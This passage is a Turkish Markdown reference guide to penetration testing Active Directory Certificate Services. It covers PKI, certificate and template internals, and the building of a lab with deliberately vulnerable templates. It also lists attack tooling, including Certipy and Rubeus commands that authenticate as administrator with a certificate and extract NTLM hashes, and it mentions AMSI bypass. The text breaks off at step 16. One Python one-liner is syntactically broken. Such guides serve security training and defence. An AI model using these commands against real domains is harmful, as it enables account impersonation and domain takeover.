# AD CS Sızma Testi Yol Haritası — Genişletilmiş Hızlı Başvuru Rehberi

> **Active Directory Certificate Services (AD CS) · 50 Adım · 5 Aşama**
> PKI temellerinden ileri düzey istismara, özel araç geliştirmeye ve kurumsal düzeyde savunmaya kadar kapsamlı bir başvuru rehberi.

---

## İçindekiler

- [Aşama 1 — Temeller ve Mimari (Adım 1–10)](#aşama-1--temeller-ve-mimari-adım-110)
- [Aşama 2 — Laboratuvar Kurulumu ve Keşif (Adım 11–20)](#aşama-2--laboratuvar-kurulumu-ve-keşif-adım-1120)
- [Aşama 3 — Yanlış Yapılandırılmış Şablon İstismarı ESC1–ESC4 (Adım 21–30)](#aşama-3--yanlış-yapılandırılmış-şablon-istismarı-esc1esc4-adım-2130)
- [Aşama 4 — Mimari, Erişim Kontrolü ve Relay Saldırıları ESC5–ESC8 (Adım 31–40)](#aşama-4--mimari-erişim-kontrolü-ve-relay-saldırıları-esc5esc8-adım-3140)
- [Aşama 5 — İleri Mühendislik, Araç Geliştirme ve Savunma (Adım 41–50)](#aşama-5--ileri-mühendislik-araç-geliştirme-ve-savunma-adım-4150)

---

## Aşama 1 — Temeller ve Mimari (Adım 1–10)

> **Hedef:** AD CS'nin arkasındaki matematiksel, kriptografik ve mimari yapıyı ve Active Directory ile olan derin entegrasyonunu kavramak.

---

### Adım 1 — Açık Anahtar Altyapısında (PKI) Uzmanlaşma

**Açıklama:**
PKI, Windows ortamlarındaki tüm sertifika tabanlı güvenliğin omurgasıdır. Açık ve özel anahtarlar (RSA, ECDSA) arasındaki matematiksel ilişkiyi, Sertifika Yetkililerinin (CA) güvenilir üçüncü taraflar olarak nasıl çalıştığını ve güven zinciri (chain-of-trust) modelinin Root CA → Subordinate CA → Son kullanıcı sertifikası şeklinde nasıl aktığını kavrayın. Dijital imzaların inkâr edilemezliği (non-repudiation) nasıl sağladığını, önceden paylaşılmış bir sır (pre-shared secret) olmadan şifreli anahtar değişiminin nasıl çalıştığını ve tüm bu çerçevenin Active Directory'deki Kerberos kimlik doğrulamasını nasıl desteklediğini inceleyin.

**Temel Kavramlar:**
- Asimetrik kriptografi (RSA, ECDSA, ECDH)
- Açık anahtar / özel anahtar çifti üretimi
- Dijital imzalar ve özet (hash) fonksiyonları (SHA-256, SHA-1)
- Güvenilir üçüncü taraf olarak Sertifika Yetkilisi (CA)
- Root CA, Subordinate CA, son kullanıcı (end-entity) sertifikaları
- Güven zinciri (chain of trust) / sertifika yolu doğrulaması
- İnkâr edilemezlik (non-repudiation) ve bütünlük (integrity)
- Anahtar şifreleme (key encipherment) ve dijital imza anahtar kullanımı arasındaki fark

**Temel Komutlar:**
```bash
openssl genrsa -out private.pem 2048
openssl rsa -in private.pem -pubout -out public.pem
openssl req -new -key private.pem -out request.csr
openssl x509 -req -in request.csr -signkey private.pem -out cert.pem -days 365
openssl x509 -in cert.pem -noout -text
```

> **Saldırı Açısından Önemi:** Güven zinciri, her ESC saldırısının temel zihinsel modelidir. ESC1–ESC8 saldırılarının tümü, CA'nın güveni NASIL verdiğindeki bir zayıflığı istismar eder; bu nedenle yanlış yapılandırmaları silahlandırmadan önce meşru güven mekanizmalarını anlamak şarttır.

---

### Adım 2 — X.509 Sertifika Yapısını Çözümleme

**Açıklama:**
X.509 v3 sertifikası, bir açık anahtarı kriptografik olarak bir kimliğe bağlayan standartlaştırılmış bir veri yapısıdır. Ham bir sertifikanın her alanını okuyabilmeli ve yorumlayabilmelisiniz. Saldırı açısından en kritik alanlar şunlardır: `Subject` (sertifikanın sahibi), `Issuer` (sertifikayı imzalayan), `Validity Period` (NotBefore/NotAfter), ESC1'de birincil saldırı yüzeyi olan `Subject Alternative Name (SAN)`, `Serial Number`, `Key Usage`, `Extended Key Usage (EKU)`, `Authority Key Identifier (AKID)` ve `Subject Key Identifier (SKID)`.

**Temel Kavramlar:**
- X.509 v3 standardı (RFC 5280)
- Subject DN (Distinguished Name): CN, O, OU, DC
- Subject Alternative Name (SAN) — DNS, IP, UPN, e-posta
- User Principal Name (UPN) — sertifikayı AD kullanıcı hesabıyla eşleştirir
- Geçerlilik süresi (NotBefore / NotAfter)
- Seri numarası ve iptal (revocation) takibi
- Key Usage bayrakları: digitalSignature, keyEncipherment, nonRepudiation
- Extended Key Usage (EKU) OID'leri
- Authority Key Identifier (AKID) ve güven zinciri bağlantısı
- Kritik (critical) ve kritik olmayan (non-critical) uzantılar

**Temel Komutlar:**
```bash
openssl x509 -in cert.pem -noout -text
openssl x509 -in cert.der -inform DER -noout -text
certutil -dump cert.pfx
certutil -v -store My
# SAN alanını özel olarak ayrıştır:
openssl x509 -in cert.pem -noout -ext subjectAltName
```

> **Saldırı Açısından Önemi:** SAN alanı — özellikle de UPN girdisi — PKINIT sırasında KDC'nin bir sertifikayı bir AD hesabıyla eşleştirmek için kullandığı alandır. ESC1, herhangi bir kullanıcıyı taklit etmek için bu alana saldırganın kontrolündeki bir UPN (ör. `Administrator@domain.local`) enjekte eder.

---

### Adım 3 — Extended Key Usage (EKU) ve OID Analizi

**Açıklama:**
EKU'lar bir sertifikanın hangi amaçlarla kullanılabileceğini kısıtlar. Ofansif açıdan kritik EKU'lar şunlardır: **Client Authentication** (`1.3.6.1.5.5.7.3.2`) — PKINIT üzerinden Kerberos oturum açmasına izin verir; **Smartcard Logon** (`1.3.6.1.4.1.311.20.2.2`) — aynı etkiye sahiptir; **Certificate Request Agent** (`1.3.6.1.4.1.311.20.2.1`) — diğer AD ilkeleri (principals) adına sertifika talep edilmesine izin verir (ESC3); **Any Purpose** (`2.5.29.37.0`) — kısıtlama yoktur, ESC2'de istismar edilir; ve **eksik EKU** — birçok uygulamada Any Purpose ile aynı şekilde değerlendirilir. Object Identifier (OID), her EKU için noktalı ondalık sayısal tanımlayıcıdır.

**Temel Kavramlar:**
- Object Identifier (OID) yapısı ve IANA/Microsoft ad alanları
- Client Authentication OID: `1.3.6.1.5.5.7.3.2`
- Smartcard Logon OID: `1.3.6.1.4.1.311.20.2.2`
- Certificate Request Agent OID: `1.3.6.1.4.1.311.20.2.1`
- Any Purpose OID: `2.5.29.37.0`
- EKU olmaması = Any Purpose olarak değerlendirilir
- PKINIT uyumlu EKU listesi
- `szOID_PKIX_KP_CLIENT_AUTH`, `szOID_MS_SC_LOGON`
- Code Signing OID: `1.3.6.1.5.5.7.3.3`
- Server Authentication OID: `1.3.6.1.5.5.7.3.1`

**Temel Komutlar:**
```bash
openssl x509 -in cert.pem -noout -text | grep -A5 "Extended Key"
certutil -v -template TemplateName | findstr EKU
# Certipy çıktısında "Extended Key Usage" bölümüne bakın
```

> **Saldırı Açısından Önemi:** Bir şablon Client Authentication veya Smartcard Logon EKU'suna sahipse VE sertifika talep edenlerin Subject/SAN belirlemesine izin veriyorsa, doğrudan istismar edilebilir (ESC1). Bir saldırı yolu seçmeden önce her şablonun EKU'sunu haritalandırın.

---

### Adım 4 — Sertifika Kodlamalarını (Encodings) Ayırt Etme

**Açıklama:**
Sertifikalar birden fazla dosya formatı ve kodlamada bulunur. Format dönüşümünde uzmanlaşmak, sızma testleri boyunca gereken pratik bir beceridir — araçlar farklı formatları kabul eder ve bunlar arasında geçiş yapmak günlük bir iş akışıdır. Temel formatlar şunlardır: **DER** (ikili kodlama, ham ASN.1); **PEM** (`-----BEGIN CERTIFICATE-----` başlıkları içine sarılmış Base64 kodlu DER); **PFX/P12** (PKCS#12, sertifika + özel anahtar + zinciri bir arada tutar, parola korumalıdır); **CRT** (genellikle PEM, ancak belirsiz olabilir); **CER** (genellikle DER, Windows'tan dışa aktarılır).

**Temel Kavramlar:**
- DER (Distinguished Encoding Rules) — ikili (binary), dahili olarak kullanılır
- PEM (Privacy Enhanced Mail) — DER'in Base64 hali, OpenSSL tarafından kullanılır
- PKCS#12 / PFX / P12 — sertifika + özel anahtar paketi
- PKCS#7 / P7B — özel anahtar olmadan sertifika zinciri
- CRT / CER — Windows'ta PEM/DER için yaygın kullanılan uzantılar
- PFX işlemleri için `openssl pkcs12`
- PFX dosyalarında parola koruması
- Certipy çıktı formatı: `.pfx` (PKCS#12)
- Rubeus girdi formatı: Base64 kodlu PFX

**Temel Komutlar:**
```bash
# PEM → DER
openssl x509 -in cert.pem -outform DER -out cert.der
# DER → PEM
openssl x509 -in cert.der -inform DER -outform PEM -out cert.pem
# PEM + anahtar → PFX
openssl pkcs12 -export -out cert.pfx -inkey key.pem -in cert.pem
# PFX → PEM sertifika + anahtar
openssl pkcs12 -in cert.pfx -nocerts -out key.pem
openssl pkcs12 -in cert.pfx -clcerts -nokeys -out cert.pem
# PFX içeriğini incele
openssl pkcs12 -in cert.pfx -info -noout
```

---

### Adım 5 — ASN.1 ve BER/DER Kodlamasına Derinlemesine Bakış

**Açıklama:**
Abstract Syntax Notation One (ASN.1), X.509 sertifikalarının yapısını bayt düzeyinde tanımlayan biçimsel dildir. Distinguished Encoding Rules (DER), ASN.1 verilerinin kurallı (canonical) ikili serileştirmesidir. Bunu anlamak şu konularda kritiktir: özel ayrıştırıcılar (parser) yazmak, bozuk biçimli sertifikaları analiz etmek, manuel PKINIT paketleri oluşturmak (Adım 45) ve istismar sırasındaki uç durumları (edge cases) hata ayıklamak. Temel yapılar şunlardır: SEQUENCE, SET, INTEGER, BIT STRING, OCTET STRING, OID, UTCTime, IA5String, UTF8String.

**Temel Kavramlar:**
- ASN.1 dilbilgisi ve tip sistemi
- DER ve BER (Basic Encoding Rules) farkı — DER katı bir alt kümedir
- TLV yapısı: Tag (Etiket), Length (Uzunluk), Value (Değer)
- SEQUENCE, SET, SEQUENCE OF, SET OF
- İlkel (primitive) tipler: INTEGER, BOOLEAN, BIT STRING, OCTET STRING, NULL, OID
- Metin (string) tipleri: UTF8String, IA5String, PrintableString, BMPString
- Zaman tipleri: UTCTime (`YYMMDDHHMMSSZ`), GeneralizedTime
- IMPLICIT ve EXPLICIT etiketleme (tagging)
- ASN.1 bağlam etiketleri (context tags): `[0]`, `[1]`, `[2]` vb.
- İnceleme için `openssl asn1parse`

**Temel Komutlar:**
```bash
openssl asn1parse -in cert.pem
openssl asn1parse -in cert.der -inform DER
openssl asn1parse -in cert.pem -strparse <offset>
# Daha ayrıntılı analiz için dumpasn1 kurun
dumpasn1 cert.der
# Python: pyasn1 veya cryptography kütüphanesini kullanın
python3 -c "from cryptography import x509; import open('cert.pem','rb').read() as d; print(x509.load_pem_x509_certificate(d))"
```

---

### Adım 6 — AD CS Kurumsal Mimarisini Haritalandırma

**Açıklama:**
AD CS, Active Directory ile derinlemesine entegre edilmiş hiyerarşik bir mimari içinde çalışır. **Enterprise CA** etki alanına (domain) dahil edilmiştir — şablonları AD'den okur, sertifikaları otomatik olarak düzenler ve `NTAuthCertificates` deposuna yayınlar. **Standalone CA** ise etki alanına dahil değildir ve manuel onay gerektirir. Standart kurumsal hiyerarşi şöyledir: çevrimdışı (offline) Root CA (standalone, hava boşluklu / air-gapped) → çevrimiçi (online) Issuing/Subordinate CA (enterprise, domain'e dahil). Issuing CA, operasyonel saldırı yüzeyidir. Bu mimariyi anlamak, hangi sistemlerin hedefleneceğini ve her ele geçirmenin ne düzeyde erişim sağlayacağını belirler.

**Temel Kavramlar:**
- Enterprise CA ve Standalone CA farkı
- Root CA (çevrimdışı, hava boşluklu en iyi uygulama)
- Subordinate / Issuing CA (çevrimiçi, domain'e dahil)
- İki katmanlı (two-tier) ve üç katmanlı (three-tier) CA hiyerarşisi
- `NTAuthCertificates` AD nesnesi — hangi CA'ların oturum açma sertifikası verebileceğini kontrol eder
- Certificate Distribution Point (CDP) — CRL'lerin yayınlandığı yer
- Authority Information Access (AIA) — düzenleyici (issuer) sertifikaların yayınlandığı yer
- AD CS rolleri: Certification Authority, Web Enrollment, NDES, CES, CEP
- `certsrv.msc` — CA yönetim konsolu
- `pkiview.msc` — Kurumsal PKI görünümü

**Temel Komutlar:**
```bash
# Domain içindeki CA'ları listele
certutil -config - -ping
certutil -CA
# CA yapılandırmasını görüntüle
certutil -getreg CA\InterfaceFlags
certutil -getreg CA\SubjectAltName
# LDAP üzerinden keşif yap
ldapsearch -H ldap://DC -b "CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local"
```

---

### Adım 7 — Sertifika Şablonlarını Anlama

**Açıklama:**
Sertifika şablonları, CA'nın hangi sertifikaları düzenleyeceğini tanımlayan taslaklardır. AD Configuration Naming Context altında nesneler olarak saklanırlar ve tüm orman (forest) genelinde çoğaltılırlar (replicated). Şablonlar şunları tanımlar: kimin kayıt (enroll) olabileceği, hangi EKU'ların dahil edileceği, kayıt olan kişinin özneyi (subject) belirleyip belirleyemeyeceği, yönetici onayının gerekip gerekmediği, anahtar uzunluğu, geçerlilik süresi ve özel anahtarların dışa aktarılabilir (exportable) olup olmadığı. Şablon yanlış yapılandırmaları (ESC1–ESC4), çoğu AD CS sızma testindeki birincil saldırı yüzeyidir. Şablon nesneleri `CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration` altında saklanır.

**Temel Kavramlar:**
- Sertifika şablonu AD nesnesi: `pKICertificateTemplate` sınıfı
- Şablon sürüm 1 (eski/legacy) ve sürüm 2 (kurumsal, otomatik kaydı/autoenrollment destekler)
- `msPKI-Certificate-Name-Flag` — özne adı sağlamayı kontrol eder (`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`)
- `msPKI-Enrollment-Flag` — onay gereksinimlerini kontrol eder (`CT_FLAG_PEND_ALL_REQUESTS`)
- `msPKI-RA-Signature` — gereken yetkili imza sayısı
- `pKIExtendedKeyUsage` — EKU listesi
- `nTSecurityDescriptor` — kayıt (enrollment) haklarını kontrol eden ACL
- Kayıt (enrollment) hakları: `Certificate-Enrollment` genişletilmiş hakkı
- Otomatik kayıt (autoenrollment) hakları: `Certificate-AutoEnrollment` genişletilmiş hakkı
- Şablon yayınlama: CA'nın `certificateTemplates` özniteliğinden bağlanır

**Temel Komutlar:**
```bash
# Şablonları LDAP üzerinden sorgula
ldapsearch -H ldap://DC -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" "(objectClass=pKICertificateTemplate)" name msPKI-Certificate-Name-Flag pKIExtendedKeyUsage
# Windows: yayınlanmış şablonları listele
certutil -catemplates
certutil -v -template TemplateName
```

---

### Adım 8 — AD CS LDAP Nesne Sınıflarını İnceleme

**Açıklama:**
AD CS meta verilerinin tamamı LDAP'ta Configuration Naming Context altında bulunur. Bu nesne sınıflarında uzmanlaşmak, gürültülü araçlar çalıştırmadan PKI altyapısını keşfetmenizi sağlar. Temel kapsayıcılar (containers) ve sınıflar: `pKIEnrollmentService` (CA başına bir tane — CA'nın sertifikasını, şablon listesini ve DNS adını içerir); `pKIAuthority` (CA'nın kendisini temsil eder); `pKICertificateTemplate` (yayınlanan her bir şablon); `certificationAuthority` (`NTAuthCertificates` ve `AIA` içindeki Root CA nesneleri); `cRLDistributionPoint`.

**Temel Kavramlar:**
- Configuration NC yolu: `CN=Configuration,DC=domain,DC=local`
- `CN=Public Key Services,CN=Services,CN=Configuration`
- `pKIEnrollmentService` — Issuing CA servis nesneleri
- `pKIAuthority` — CA yetki nesneleri
- `pKICertificateTemplate` — şablon taslak nesneleri
- `certificationAuthority` — NTAuthCertificates, AIA, CDP içindeki nesneler
- `cRLDistributionPoint` — CRL yayınlama noktaları
- `dNSHostName` özniteliği — CA sunucusu ana bilgisayar adı
- `cACertificate` özniteliği — CA'nın kendi sertifikası (DER kodlu)
- `certificateTemplates` özniteliği — bir CA'da yayınlanan şablonların listesi

**Temel Komutlar:**
```bash
# Kayıt servislerini (CA'ları) listele
ldapsearch -H ldap://DC -b "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local" "(objectClass=pKIEnrollmentService)" dNSHostName certificateTemplates
# NTAuthCertificates'ı listele
ldapsearch -H ldap://DC -b "CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local"
# Windows üzerinde ADSI Edit: Configuration > Services > Public Key Services yoluna gidin
```

---

### Adım 9 — Sertifika Tabanlı Kimlik Doğrulamayı (PKINIT) Çözümleme

**Açıklama:**
PKINIT (Public Key Initial Authentication), bir kullanıcının parola yerine sertifika kullanarak KDC'ye kimlik doğrulaması yapmasını sağlayan Kerberos uzantısıdır. Akış şu şekildedir: (1) İstemci PKINIT uyumlu bir EKU'ya sahip sertifika seçer; (2) İstemci, sertifikayı ve imzalı bir `PA-PK-AS-REQ` yapısını içeren bir `AS-REQ` oluşturur; (3) KDC, sertifikayı `NTAuthCertificates` içindeki güvenilir CA'lara karşı doğrular ve sertifikayı UPN veya açık eşleme (explicit mapping) yoluyla bir AD hesabıyla eşleştirir; (4) KDC, hesabın uzun vadeli anahtarıyla şifrelenmiş bir TGT düzenler; (5) İstemci, CA imzalı sertifikayı kullanarak şifreyi çözer. Tüm sertifika tabanlı saldırıların nihayetinde istismar ettiği mekanizma budur.

**Temel Kavramlar:**
- Kerberos AS-REQ / AS-REP protokolü
- `PA-PK-AS-REQ` ön kimlik doğrulama (pre-authentication) verisi (PKINIT)
- `PA-PK-AS-REP` — KDC'nin oturum anahtarını içeren yanıtı
- Sertifika-hesap eşlemesi: AD'de UPN SAN araması
- `NTAuthCertificates` — oturum açma için hangi CA'lara güvenildiği
- KDC sertifika doğrulaması: zincir, iptal (revocation), EKU kontrolü
- PKINIT'te Diffie-Hellman anahtar değişimi
- `KERB-CERTIFICATE-INFO` yapısı
- `U2U` (User-to-User) PKINIT varyantı
- Shadow Credentials (`msDS-KeyCredentialLink` üzerinden alternatif PKINIT istismarı)

**Temel Komutlar:**
```bash
# Sertifika kullanarak TGT talep et (Certipy)
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
# Sertifika kullanarak TGT talep et (Rubeus)
Rubeus.exe asktgt /certificate:base64cert /password:pfxpass /domain:domain.local /dc:10.10.10.10 /ptt
# TGT'den NTLM hash çıkar (Certipy hash'i otomatik olarak yazdırır)
certipy auth -pfx admin.pfx -dc-ip 10.10.10.10 -username administrator -domain domain.local
```

---

### Adım 10 — Sertifika İptal (Revocation) Mekanizmalarını Analiz Etme

**Açıklama:**
Sertifika iptali, bir CA'nın sertifikaları süreleri dolmadan önce geçersiz kılmasını sağlar. İki mekanizma mevcuttur: **CRL (Certificate Revocation List)** — iptal edilmiş seri numaralarının periyodik olarak yayınlanan, CA imzalı listesi; **OCSP (Online Certificate Status Protocol)** — tekil sertifika durumu için gerçek zamanlı sorgu-yanıt protokolü. İptal mekanizmalarını anlamak hem ofansif kalıcılık (çalınan sertifikanız iptal edilebilir mi?) hem de savunma amaçlı müdahale (istismar edilen bir sertifikayı ne kadar hızlı iptal edebilirsiniz?) açısından önemlidir. CRL önbelleklemesi (caching), iptalin pratikte yayılmasının saatler veya günler alabileceği anlamına gelir — bu da kritik bir ofansif avantajdır.

**Temel Kavramlar:**
- Certificate Revocation List (CRL) — RFC 5280
- CRL Distribution Point (CDP) — CRL'nin yayınlandığı URL
- Delta CRL ve Base CRL farkı
- CRL önbellekleme ve geçerlilik penceresi (`nextUpdate` alanı)
- OCSP (Online Certificate Status Protocol) — RFC 6960
- OCSP stapling
- OCSP yanıtlayıcı (responder) sertifikası
- `authorityInformationAccess` uzantısı (AIA)
- İptal neden kodları: keyCompromise, cACompromise, affiliationChanged, superseded, cessationOfOperation, certificateHold
- Microsoft CA'da manuel iptal için `certutil -revoke`
- Kalıcılık etkisi: CRL gecikmesi, yeni ele geçirilmiş sertifikaların saatlerce geçerli kalabileceği anlamına gelir

**Temel Komutlar:**
```bash
# CRL'yi indir ve incele
openssl crl -in crl.pem -text -noout
certutil -url cert.pem         # CDP/OCSP üzerinden iptal durumunu kontrol et
certutil -verify -urlfetch cert.pem
# OCSP sorgusu
openssl ocsp -issuer issuer.pem -cert cert.pem -url http://ocsp.domain.local -resp_text
```

---

## Aşama 2 — Laboratuvar Kurulumu ve Keşif (Adım 11–20)

> **Hedef:** Özel test ortamınızı oluşturmak ve hedef ağ içindeki AD CS altyapısını keşfetmek için gereken tekniklerde uzmanlaşmak.

---

### Adım 11 — Çoklu Etki Alanına (Multi-Domain) Sahip Laboratuvar Ortamı Kurma

**Açıklama:**
Gerçekçi bir laboratuvar için en azından şunlar gerekir: Kök Etki Alanı (Root Domain - `corp.local`) için bir Windows Server, Alt Etki Alanı (Child Domain - `child.corp.local`) için bir Windows Server ve özel bir CA sunucusu. Hyper-V, VMware veya VirtualBox kullanın. Sertifika kaydını (enrollment) test etmek için domain'e dahil edilmiş bir Windows 10/11 iş istasyonu ekleyin. Sık sık anlık görüntü (snapshot) alın. Laboratuvarın izole kalması için NAT ağı kullanın. GUI yönetimi için iş istasyonuna RSAT araçlarını kurun. İki etki alanlı bir kurulum, etki alanları arası (cross-domain) şablon istismarını (Adım 29) ve ormanlar arası (cross-forest) senaryoları test etmek için kritiktir.

**Temel Kavramlar:**
- Windows Server 2019/2022 değerlendirme (evaluation) lisansları
- Active Directory Domain Services (AD DS) rolü
- Orman kök etki alanı (forest root domain) ve alt etki alanı (child domain) güven ilişkileri
- AD çoğaltması (replication) ve Configuration NC çoğaltması
- AD için DNS yapılandırması (kritik — yanlış yapılandırılmış DNS her şeyi bozar)
- Etki alanı işlev düzeyi (domain functional level) ve orman işlev düzeyi (forest functional level)
- RSAT (Remote Server Administration Tools)
- Anlık görüntü (snapshot) disiplini: her büyük değişiklikten önce ve sonra
- DC ve CA sunucuları için statik IP adresleme
- Hyper-V / VMware / VirtualBox

**Temel Komutlar (PowerShell):**
```powershell
# AD DS rolünü kur
Install-WindowsFeature AD-Domain-Services -IncludeManagementTools
# Domain Controller olarak yükselt (promote)
Install-ADDSForest -DomainName "corp.local" -SafeModeAdministratorPassword (Read-Host -AsSecureString)
# Alt etki alanı (child domain) ekle
Install-ADDSDomain -NewDomainName "child" -ParentDomainName "corp.local" -DomainType ChildDomain
```

---

### Adım 12 — Enterprise CA Kurulumu ve Yapılandırması

**Açıklama:**
Active Directory Certificate Services (AD CS) Windows Server rolünü özel bir üye sunucuya (DC üzerine değil) kurun. Kurulum sırasında **Enterprise Root CA** seçeneğini seçin (laboratuvar kolaylığı için — üretim ortamlarında çevrimdışı Root + çevrimiçi Issuing kullanılır). CA, sertifikasını otomatik olarak AD'ye yayınlayacak ve LDAP'ta bir `pKIEnrollmentService` nesnesi olarak görünecektir. Kurulumdan sonra CA'yı uygun CDP ve AIA konumlarıyla yapılandırın, denetlemeyi (auditing) etkinleştirin ve isteğe bağlı olarak `EDITF_ATTRIBUTESUBJECTALTNAME2` bayrağını etkinleştirin (ESC6 simülasyonu için).

**Temel Kavramlar:**
- AD CS Windows Server rolü
- Kurulum aşamasında Enterprise CA ve Standalone CA ayrımı
- CA adı ve CA türü (Root veya Subordinate)
- Kriptografik sağlayıcı seçimi (RSA 2048 / 4096, SHA-256)
- CA veritabanı konumu
- CDP (CRL Distribution Point) URL yapılandırması
- AIA (Authority Information Access) URL yapılandırması
- `certsrv.msc` — Certification Authority yönetim konsolu
- CA'nın AD'ye yayınlanması (`NTAuthCertificates`, `AIA`, `CDP` LDAP nesneleri)
- Sertifika işlemleri için denetim politikası (Event ID 4886, 4887, 4888)

**Temel Komutlar (PowerShell):**
```powershell
# AD CS rolünü kur
Install-WindowsFeature ADCS-Cert-Authority -IncludeManagementTools
# Enterprise Root CA olarak yapılandır
Install-AdcsCertificationAuthority -CAType EnterpriseRootCA -CACommonName "CORP-CA" -KeyLength 2048 -HashAlgorithmName SHA256 -Force
# EDITF_ATTRIBUTESUBJECTALTNAME2 bayrağını etkinleştir (ESC6 laboratuvarı için)
certutil -setreg CA\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
net stop certsvc && net start certsvc
```

---

### Adım 13 — HTTP Kayıt (Enrollment) Arayüzlerini Etkinleştirme

**Açıklama:**
Birçok AD CS web tabanlı kayıt arayüzü hem saldırı yüzeyi olarak hem de kurumsal ortamlarda sıkça karşılaşılan eski (legacy) altyapılar olarak anlaşılması kritik bileşenlerdir. **Certificate Enrollment Web Service (CES)** ve **Certificate Enrollment Policy Web Service (CEP)** modern kayıt işlemlerini yönetir. **Web Enrollment (`/certsrv/`)** ise eski IIS tabanlı arayüzdür — kritik olarak birçok ortamda varsayılan olarak HTTP (HTTPS değil) üzerinden çalışır ve bu da onu NTLM relay (ESC8) saldırısına açık hale getirir. Gerçek dünyadaki maruziyeti simüle etmek için laboratuvarınızda bunların tamamını etkinleştirin.

**Temel Kavramlar:**
- Web Enrollment rolü (`certsrv/`): IIS üzerinde barındırılır, eski NTLM kimlik doğrulaması kullanır
- Certificate Enrollment Web Service (CES): HTTPS, Kerberos/sertifika kimlik doğrulaması
- Certificate Enrollment Policy Web Service (CEP): politika uç noktası
- Network Device Enrollment Service (NDES): ağ cihazları için SCEP
- IIS kimlik doğrulama ayarları: Windows Authentication, Anonymous
- HTTP ve HTTPS farkı — HTTP, NTLM relay'i mümkün kılar (ESC8 ön koşulu)
- `/certsrv/certfnsh.asp` — ESC8'de relay yapılan özel uç nokta
- Extended Protection for Authentication (EPA) — relay saldırısına karşı önlem
- IIS uygulama havuzu (application pool) kimliği

**Temel Komutlar (PowerShell):**
```powershell
Install-WindowsFeature ADCS-Web-Enrollment -IncludeManagementTools
Install-AdcsWebEnrollment -Force
# HTTP'yi zorla (ESC8 laboratuvarı için HTTPS bağlamasını kaldır):
# IIS Manager'da: Bindings → HTTPS'yi kaldırın, 80 numaralı portta HTTP'yi bırakın
```

---

### Adım 14 — Zafiyetli Şablonlar Dağıtma

**Açıklama:**
Laboratuvarınızda ESC1'den ESC8'e kadar olan zafiyetlere yol açan yanlış yapılandırmaları kasıtlı olarak taklit eden özel sertifika şablonları oluşturun. ESC1 için: `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` bayrağını etkinleştirin, Client Authentication EKU ekleyin, Domain Users grubuna kayıt (enrollment) hakları verin. ESC2 için: EKU'yu `Any Purpose` olarak ayarlayın veya boş bırakın. ESC3 için: `Certificate Request Agent` EKU'sunu dahil edin. ESC4 için: Domain Users grubuna şablon nesnesi üzerinde `WriteDacl` veya `WriteOwner` yetkisi verin. İstismar aşamalarında referans olması için her şablonun tam yanlış yapılandırmasını belgeleyin.

**Temel Kavramlar:**
- `msPKI-Certificate-Name-Flag` içinde `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` (değer: 0x00000001)
- `CT_FLAG_PEND_ALL_REQUESTS` — yönetici onayı bayrağı
- Kayıt (enrollment) hakları ACE: `Certificate-Enrollment` genişletilmiş hak GUID'si
- `msPKI-RA-Signature` — gereken ortak imzalayıcı (co-signer) sayısı (0 olduğunda ESC3 atlatması)
- Şablon ACL'si: `WriteDacl`, `WriteOwner`, `WriteProperty` izinleri
- Şablon yayınlama: CA her şablonu açıkça yayınlamalıdır
- Yerleşik şablonları temel olarak çoğaltma (duplicate)
- Şablon OID benzersizlik gereksinimi
- `msPKI-Private-Key-Flag`: `EXPORTABLE_KEY` bayrağı

**Temel Komutlar:**
```powershell
# GUI üzerinden şablon çoğaltma: certtmpl.msc → sağ tık → Duplicate
# Şablonu CA'da yayınla:
Add-CATemplate -TemplateName "ESC1-Template"
# ADSI Edit veya PowerShell ile Name Flags değerini ayarla:
Set-ADObject -Identity "CN=ESC1-Template,CN=Certificate Templates,..." -Replace @{"msPKI-Certificate-Name-Flag"=1}
```

---

### Adım 15 — Saldırı Araç Setini Oluşturma

**Açıklama:**
Modern AD CS saldırı araç seti oldukça oturmuştur. **Certipy** (Python, Linux yerlisi), keşif ve istismar için birincil hepsi-bir-arada araçtır. **Certify** (C#, Windows üzerinde çalışır), aynı keşfi domain'e dahil edilmiş bir oturum bağlamında gerçekleştirir. **Rubeus** (C#) tüm Kerberos işlemlerini yönetir — sertifikalardan TGT talep etme, Pass-the-Ticket gerçekleştirme. **BloodHound + SharpHound**, AD CS düğümleri (nodes) dahil saldırı yollarını görselleştirir. **Impacket** (`ntlmrelayx`, `secretsdump`), ESC8 relay ve DCSync için vazgeçilmezdir. Laboratuvar ağınızda bir Kali veya Ubuntu saldırgan makinesi kurun.

**Temel Kavramlar:**
- Certipy: `certipy find`, `certipy req`, `certipy auth`, `certipy relay`
- Certify: `Certify.exe find /vulnerable`
- Rubeus: `asktgt`, `asktgs`, `ptt`, `dump`, `kerberoast`
- BloodHound / SharpHound: AD CS düğümleri (`ADCS`, `CertTemplate`, `EnrollmentService`)
- Impacket: `ntlmrelayx.py`, `secretsdump.py`, `getPac.py`
- Mimikatz: `crypto::certificates`, `lsadump::dcsync`
- PowerView: AD keşfi için tamamlayıcı araç
- Araç izolasyonu için Python sanal ortamları (virtual environments)
- Windows hedeflerinde C# araçlarını çalıştırmak için AMSI atlatma (bypass) teknikleri

**Temel Komutlar:**
```bash
# Certipy kurulumu
pip3 install certipy-ad
# Certipy keşfini çalıştır
certipy find -u user@domain.local -p password -dc-ip 10.10.10.10 -vulnerable
# Certify çalıştır (Windows üzerinden)
Certify.exe find /vulnerable
# BloodHound'u başlat
bloodhound &
# SharpHound'u çalıştır
SharpHound.exe -c All --zipfilename loot.zip
```

---

### Adım 16 — Pasif Ağ Keşfi Gerçekleştirme

**Açıklama:**
